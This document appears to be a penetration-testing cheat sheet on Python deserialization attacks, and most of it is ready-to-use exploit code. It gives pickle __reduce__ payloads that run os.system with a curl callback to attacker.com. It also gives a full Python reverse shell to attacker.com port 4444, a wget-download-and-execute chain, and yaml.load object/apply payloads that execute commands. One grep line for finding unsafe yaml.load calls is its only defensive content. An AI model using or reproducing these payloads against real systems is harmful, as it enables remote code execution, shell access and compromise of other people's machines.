# Python Deserialization

Python's `pickle` executes arbitrary code during deserialization through the
`__reduce__` method. There is no safe way to deserialize untrusted pickle data.

### pickle RCE

```python
import pickle, os, base64

class Exploit:
    def __reduce__(self):
        return (os.system, ('curl http://attacker.com/callback',))

payload = pickle.dumps(Exploit())
print(base64.b64encode(payload).decode())

# Reverse shell variant
class ReverseShell:
    def __reduce__(self):
        return (os.system, (
            'python3 -c \'import socket,subprocess,os;'
            's=socket.socket();s.connect(("attacker.com",4444));'
            'os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);'
            'os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])\'',))

# Chained multi-step payload
class ChainedExploit:
    def __reduce__(self):
        return (eval, ("__import__('os').system('wget http://attacker.com/i -O /tmp/i && chmod +x /tmp/i && /tmp/i')",))
```

### yaml.load RCE

`yaml.load()` without a safe loader permits arbitrary object instantiation.

```yaml
# Direct command execution
!!python/object/apply:os.system
- "curl http://attacker.com/callback"

# Subprocess with output
!!python/object/apply:subprocess.check_output
- ["id"]
```

```bash
# Find unsafe yaml.load in codebase
grep -rn "yaml\.load\s*(" --include="*.py" /path/to/codebase
```

### Other Python Vectors

```python
import shelve   # Uses pickle internally -- RCE on shelve.open() of attacker-controlled .db
import marshal  # Code object injection via marshal.loads()
import jsonpickle  # Third-party, same risks as pickle via jsonpickle.decode()
```

---
